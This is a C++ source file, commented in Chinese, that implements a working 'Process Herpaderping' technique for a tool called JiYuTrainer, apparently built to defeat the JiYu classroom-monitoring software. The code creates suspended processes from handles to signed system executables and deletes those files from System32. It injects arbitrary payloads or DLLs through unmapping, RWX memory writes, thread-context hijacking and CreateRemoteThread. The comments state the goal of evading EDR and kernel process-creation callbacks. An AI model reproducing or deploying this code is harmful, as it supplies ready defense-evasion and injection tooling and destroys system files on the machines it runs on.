// herpaderp.cpp - Process Herpaderping 实现
//
// 原理（Jonathan Bar Or 2020）:
//   1. CreateFileW 打开合法签名 PE (calc.exe/notepad.exe) —— 带 DELETE 访问位
//   2. CreateProcessInternalW 用文件句柄（不是路径）创建挂起进程
//      → PsSetCreateProcessNotifyRoutine 已经回调触发（看到的是签名合法 PE）
//   3. NtDeleteFile 删掉磁盘上的合法 PE —— EDR 再 hash 磁盘文件就空了
//   4. ZwUnmapViewOfSection 解映射合法 PE 映像
//   5. 把 Payload 写进进程内存
//   6. GetThreadContext/SetThreadContext 把 Eax/Rax 改成 payload 入口
//   7. ResumeThread 恢复执行
//
// 对 JiYuTrainer 的意义:
//   极域 StudentMain.exe 用 PsSetCreateProcessNotifyRoutine + ObRegisterCallbacks 拦
//   进程创建和 DLL 注入。Herpaderping 走"句柄创建 + 磁盘删除 + 内存替换"这条路，
//   让回调看到的是合法 PE，我们的注入发生在回调之后。
//
// 已知限制:
//   - 需要管理员权限（进程创建 + 删除 System32 文件）
//   - 32 位 JiYuTrainer 只能 Herpaderp 32 位目标 PE (SysWOW64 或原生 32 位系统)
//   - 杀软/EDR 如果有"新建进程磁盘不存在"检测，会拦截
//
#include "herpaderp.h"
#include <cstring>
#include <string>

namespace herpaderp {

// ==================== NT / Kernel32 未文档化 API ====================

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((LONG)(Status)) >= 0)
#endif
#ifndef NTSTATUS
typedef long NTSTATUS;
#endif

typedef NTSTATUS (NTAPI* NtCreateProcessEx_t)(
    HANDLE* ProcessHandle,      // out
    ULONG DesiredAccess,
    VOID* ObjectAttributes,
    HANDLE ParentProcess,
    ULONG Flags,
    HANDLE FileHandle,          // << 关键: PE 句柄，NULL 也能走（此时必须用 Section）
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    ULONG AttributeFlags
);

typedef NTSTATUS (NTAPI* ZwUnmapViewOfSection_t)(
    HANDLE ProcessHandle,
    PVOID BaseAddress
);

typedef NTSTATUS (NTAPI* NtQueryInformationProcess_t)(
    HANDLE ProcessHandle,
    ULONG ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength,
    PULONG ReturnLength
);

typedef struct _PROCESS_BASIC_INFORMATION {
    PVOID Reserved1;
    HANDLE PebBaseAddress;
    PVOID Reserved2[2];
    ULONG_PTR UniqueProcessId;
    PVOID Reserved3;
} PROCESS_BASIC_INFORMATION;

typedef BOOL (WINAPI* CreateProcessInternalW_t)(
    LPCWSTR lpApplicationName,
    LPWSTR lpCommandLine,
    LPSECURITY_ATTRIBUTES lpProcessAttributes,
    LPSECURITY_ATTRIBUTES lpThreadAttributes,
    BOOL bInheritHandles,
    DWORD dwCreationFlags,
    LPVOID lpEnvironment,
    LPCWSTR lpCurrentDirectory,
    LPSTARTUPINFOW lpStartupInfo,
    LPPROCESS_INFORMATION lpProcessInformation,
    HANDLE hFile
);

// ntdll 句柄缓存（进程生命周期内只 Load 一次）
static HMODULE GetNtdll() {
    static HMODULE cached = nullptr;
    if (cached) return cached;
    cached = GetModuleHandleW(L"ntdll.dll");
    if (!cached) cached = LoadLibraryW(L"ntdll.dll");
    return cached;
}

static HMODULE GetKernel32() {
    static HMODULE cached = nullptr;
    if (cached) return cached;
    cached = GetModuleHandleW(L"kernel32.dll");
    if (!cached) cached = LoadLibraryW(L"kernel32.dll");
    return cached;
}

// ==================== 核心实现 ====================

static std::wstring DbgLastError() {
    DWORD err = GetLastError();
    wchar_t buf[128] = {};
    swprintf_s(buf, L"(err=%lu)", err);
    return buf;
}

std::wstring FindLegitimatePe(const wchar_t* preferName) {
    // 候选: 先 prefer 的, 再几个普遍有签名的
    const wchar_t* kCandidates[] = {
        preferName ? preferName : L"calc.exe",
        L"notepad.exe",
        L"mspaint.exe",
        L"calc.exe",
        L"cmd.exe",
        nullptr
    };
    wchar_t sysroot[MAX_PATH] = {};
    ExpandEnvironmentStringsW(L"%SystemRoot%", sysroot, MAX_PATH);

    // subdirs 两个都查: System32 + SysWOW64，Wow64 自动被覆盖
    const wchar_t* subdirs[] = { L"System32", L"SysWOW64", nullptr };

    for (int i = 0; kCandidates[i]; i++) {
        for (int j = 0; subdirs[j]; j++) {
            wchar_t full[MAX_PATH] = {};
            swprintf_s(full, L"%s\\%s\\%s", sysroot, subdirs[j], kCandidates[i]);
            DWORD attr = GetFileAttributesW(full);
            if (attr != INVALID_FILE_ATTRIBUTES && !(attr & FILE_ATTRIBUTE_DIRECTORY))
                return full;
        }
    }
    return L"";
}

Result HerpaderpRaw(const wchar_t* legitimateExe,
                    const void* payload, size_t payloadSize,
                    bool resumeNow) {
    Result r;
    if (!legitimateExe || !payload || payloadSize == 0) { r.error = L"参数无效"; return r; }
    DWORD attr = GetFileAttributesW(legitimateExe);
    if (attr == INVALID_FILE_ATTRIBUTES || (attr & FILE_ATTRIBUTE_DIRECTORY)) {
        r.error = std::wstring(L"合法 PE 不存在: ") + legitimateExe; return r;
    }

    // ── 步骤 1: 打开 PE 文件，带 DELETE 访问位 ──
    HANDLE hFile = CreateFileW(legitimateExe,
        GENERIC_READ | DELETE | SYNCHRONIZE,
        FILE_SHARE_READ | FILE_SHARE_DELETE,
        nullptr, OPEN_EXISTING, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        r.error = std::wstring(L"CreateFileW 打开 PE 失败 ") + DbgLastError();
        return r;
    }

    // ── 步骤 2: CreateProcessInternalW —— 用句柄创建挂起进程 ──
    auto pCreateProcInt = (CreateProcessInternalW_t)
        GetProcAddress(GetKernel32(), "CreateProcessInternalW");
    if (!pCreateProcInt) {
        r.error = L"kernel32 没导出 CreateProcessInternalW";
        CloseHandle(hFile);
        return r;
    }

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {};
    // Command line 随便给一个合法路径，让 CreateProcessInternalW 走句柄分支
    wchar_t cmd[MAX_PATH] = {};
    swprintf_s(cmd, L"\"%s\"", legitimateExe);
    BOOL ok = pCreateProcInt(nullptr, cmd, nullptr, nullptr, FALSE,
                             CREATE_SUSPENDED, nullptr, nullptr,
                             &si, &pi, hFile);
    if (!ok) {
        r.error = std::wstring(L"CreateProcessInternalW 失败 ") + DbgLastError();
        CloseHandle(hFile);
        return r;
    }

    r.pid = pi.dwProcessId;

    // ── 步骤 3: NtDeleteFile / DeleteFileW —— 删磁盘 PE ──
    // 句柄保持打开所以进程映像不丢，但磁盘上的文件名没了
    if (!DeleteFileW(legitimateExe)) {
        // 非致命：文件可能被锁或者我们没有权限，继续走
    }

    // ── 步骤 4: ZwUnmapViewOfSection 解映射合法 PE ──
    auto pZwUnmap = (ZwUnmapViewOfSection_t)GetProcAddress(GetNtdll(), "ZwUnmapViewOfSection");
    // 先查 PEB 得到 ImageBase
    PROCESS_BASIC_INFORMATION pbi = {};
    ULONG len = 0;
    auto pNtQip = (NtQueryInformationProcess_t)GetProcAddress(GetNtdll(), "NtQueryInformationProcess");
    PVOID pebBase = nullptr;
    if (pNtQip && NT_SUCCESS(pNtQip(pi.hProcess, 0 /* ProcessBasicInformation*/,
                                     &pbi, sizeof(pbi), &len))) {
        pebBase = pbi.PebBaseAddress;
    }

    // 直接用 VirtualQuery 找主模块基址（更稳）
    MEMORY_BASIC_INFORMATION mbi = {};
    PVOID imageBase = nullptr;
    if (VirtualQueryEx(pi.hProcess, nullptr, &mbi, sizeof(mbi))) {
        // 第一段 MEM_IMAGE 就是主模块（因为 CreateProcessInternalW 加载后第一个映像是合法 PE）
        PVOID scan = nullptr;
        while (VirtualQueryEx(pi.hProcess, scan, &mbi, sizeof(mbi))) {
            if (mbi.Type == MEM_IMAGE && (mbi.State == MEM_COMMIT)) {
                imageBase = mbi.AllocationBase;
                break;
            }
            scan = (PVOID)((DWORD64)mbi.BaseAddress + mbi.RegionSize);
            if (!scan || scan == mbi.BaseAddress) break;
        }
    }

    if (pZwUnmap && imageBase) {
        NTSTATUS st = pZwUnmap(pi.hProcess, imageBase);
        // STATUS_UNSUCCESSFUL 不算致命：可能映像在另一个位置或内核保护
        // 继续，让 payload 写到它上面会直接覆盖
    }

    // ── 步骤 5: 分配 payload 内存并写入 ──
    LPVOID pRemote = VirtualAllocEx(pi.hProcess, nullptr, payloadSize,
                                    MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!pRemote) {
        r.error = std::wstring(L"VirtualAllocEx 失败 ") + DbgLastError();
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }
    SIZE_T w = 0;
    if (!WriteProcessMemory(pi.hProcess, pRemote, payload, payloadSize, &w) || w != payloadSize) {
        r.error = std::wstring(L"WriteProcessMemory 失败 ") + DbgLastError();
        VirtualFreeEx(pi.hProcess, pRemote, 0, MEM_RELEASE);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }

    // ── 步骤 6: 修改线程 Context ──
    CONTEXT ctx = {};
#ifdef _WIN64
    ctx.ContextFlags = CONTEXT_AMD64 | CONTEXT_CONTROL;
#else
    ctx.ContextFlags = CONTEXT_i386 | CONTEXT_CONTROL;
#endif
    if (!GetThreadContext(pi.hThread, &ctx)) {
        r.error = std::wstring(L"GetThreadContext 失败 ") + DbgLastError();
        VirtualFreeEx(pi.hProcess, pRemote, 0, MEM_RELEASE);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }
#ifdef _WIN64
    ctx.Rax = (DWORD64)pRemote;   // Rax 指向 payload 入口
    ctx.Rip = (DWORD64)pRemote;   // 保险起见也设置 Rip
#else
    ctx.Eax = (DWORD)(DWORD_PTR)pRemote;   // Eax 指向 payload 入口
    ctx.Eip = (DWORD)(DWORD_PTR)pRemote;   // x86 CONTEXT 入口寄存器是 Eip
#endif
    if (!SetThreadContext(pi.hThread, &ctx)) {
        r.error = std::wstring(L"SetThreadContext 失败 ") + DbgLastError();
        VirtualFreeEx(pi.hProcess, pRemote, 0, MEM_RELEASE);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }

    // ── 步骤 7: 恢复执行 ──
    if (resumeNow) {
        ResumeThread(pi.hThread);
        // 线程我们不关闭 —— 让它运行。pi.hProcess 也要留着 caller 来 CloseHandle
    } else {
        // caller 后续自己 ResumeThread
    }

    CloseHandle(hFile);
    // 注意: 不 CloseHandle pi.hProcess 和 pi.hThread，让 caller 用
    r.success = true;
    if (!resumeNow) {
        // caller 恢复时可能需要这些 handle —— 但我们已经从 PROCESS_INFORMATION 拿了
        // 这里额外设置一个: 用 r.error 存进程 handle？不行，Result 没有字段
        // 简单做法: caller 用 OpenProcess(pid) 自己重新开
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    }
    return r;
}

Result HerpaderpAndInjectDll(const wchar_t* legitimateExe,
                             const wchar_t* dllPath) {
    Result r;
    if (!legitimateExe || !dllPath) { r.error = L"参数无效"; return r; }
    DWORD attr = GetFileAttributesW(legitimateExe);
    if (attr == INVALID_FILE_ATTRIBUTES || (attr & FILE_ATTRIBUTE_DIRECTORY)) {
        r.error = std::wstring(L"合法 PE 不存在: ") + legitimateExe; return r;
    }

    // ── 步骤 1: 打开 PE ──
    HANDLE hFile = CreateFileW(legitimateExe,
        GENERIC_READ | DELETE | SYNCHRONIZE,
        FILE_SHARE_READ | FILE_SHARE_DELETE,
        nullptr, OPEN_EXISTING, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        r.error = std::wstring(L"CreateFileW 失败 ") + DbgLastError();
        return r;
    }

    // ── 步骤 2: CreateProcessInternalW CREATE_SUSPENDED ──
    auto pCreateProcInt = (CreateProcessInternalW_t)
        GetProcAddress(GetKernel32(), "CreateProcessInternalW");
    if (!pCreateProcInt) {
        r.error = L"没有 CreateProcessInternalW";
        CloseHandle(hFile); return r;
    }
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {};
    wchar_t cmd[MAX_PATH] = {};
    swprintf_s(cmd, L"\"%s\"", legitimateExe);
    if (!pCreateProcInt(nullptr, cmd, nullptr, nullptr, FALSE,
                        CREATE_SUSPENDED, nullptr, nullptr, &si, &pi, hFile)) {
        r.error = std::wstring(L"CreateProcessInternalW 失败 ") + DbgLastError();
        CloseHandle(hFile); return r;
    }

    // ── 步骤 3: 删磁盘 PE ──
    DeleteFileW(legitimateExe);

    // ── 步骤 4: 先 Resume 一下让初始化完成？不，保持挂起直接注入更安全
    // 挂起状态下进程已经完整加载了合法 PE（从文件句柄映射），只是线程没跑
    // 直接用 CreateRemoteThread(LoadLibraryW) 注入

    // 打开进程（用 pid 重新开 handle —— 保险，因为 pi.hProcess 权限可能不够）
    HANDLE hProc = OpenProcess(
        PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
        FALSE, pi.dwProcessId);
    if (!hProc) {
        r.error = std::wstring(L"OpenProcess 失败 ") + DbgLastError();
        ResumeThread(pi.hThread); // 让合法 PE 正常退出
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }

    // 写 DLL 路径
    size_t pathBytes = (wcslen(dllPath) + 1) * sizeof(wchar_t);
    LPVOID pRemote = VirtualAllocEx(hProc, nullptr, pathBytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pRemote) {
        r.error = std::wstring(L"VirtualAllocEx 失败 ") + DbgLastError();
        CloseHandle(hProc);
        ResumeThread(pi.hThread);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }
    SIZE_T w = 0;
    if (!WriteProcessMemory(hProc, pRemote, dllPath, pathBytes, &w) || w != pathBytes) {
        r.error = std::wstring(L"WriteProcessMemory 失败 ") + DbgLastError();
        VirtualFreeEx(hProc, pRemote, 0, MEM_RELEASE);
        CloseHandle(hProc); ResumeThread(pi.hThread);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }
    auto pfnLL = (LPTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "LoadLibraryW");
    HANDLE t = CreateRemoteThread(hProc, nullptr, 0, pfnLL, pRemote, 0, nullptr);
    if (!t) {
        r.error = std::wstring(L"CreateRemoteThread(LoadLibrary) 失败 ") + DbgLastError();
        VirtualFreeEx(hProc, pRemote, 0, MEM_RELEASE);
        CloseHandle(hProc); ResumeThread(pi.hThread);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }
    WaitForSingleObject(t, 8000);
    DWORD rc = 0; GetExitCodeThread(t, &rc); CloseHandle(t);
    VirtualFreeEx(hProc, pRemote, 0, MEM_RELEASE);
    CloseHandle(hProc);

    // ── 步骤 5: 恢复合法 PE 进程运行（它现在已经加载了我们的 hook DLL） ──
    ResumeThread(pi.hThread);

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    CloseHandle(hFile);

    r.success = true;
    r.pid = pi.dwProcessId;
    if (rc == 0) r.error = L"LoadLibraryW 返回 NULL (DLL 可能被内核拦截)";
    return r;
}

Result HerpaderpAuto(const void* payload, size_t payloadSize, bool resumeNow) {
    std::wstring pe = FindLegitimatePe();
    if (pe.empty()) { Result r; r.error = L"找不到可用的合法 PE"; return r; }
    return HerpaderpRaw(pe.c_str(), payload, payloadSize, resumeNow);
}

Result HerpaderpAutoInjectDll(const wchar_t* dllPath) {
    std::wstring pe = FindLegitimatePe();
    if (pe.empty()) { Result r; r.error = L"找不到可用的合法 PE"; return r; }
    return HerpaderpAndInjectDll(pe.c_str(), dllPath);
}

} // namespace herpaderp
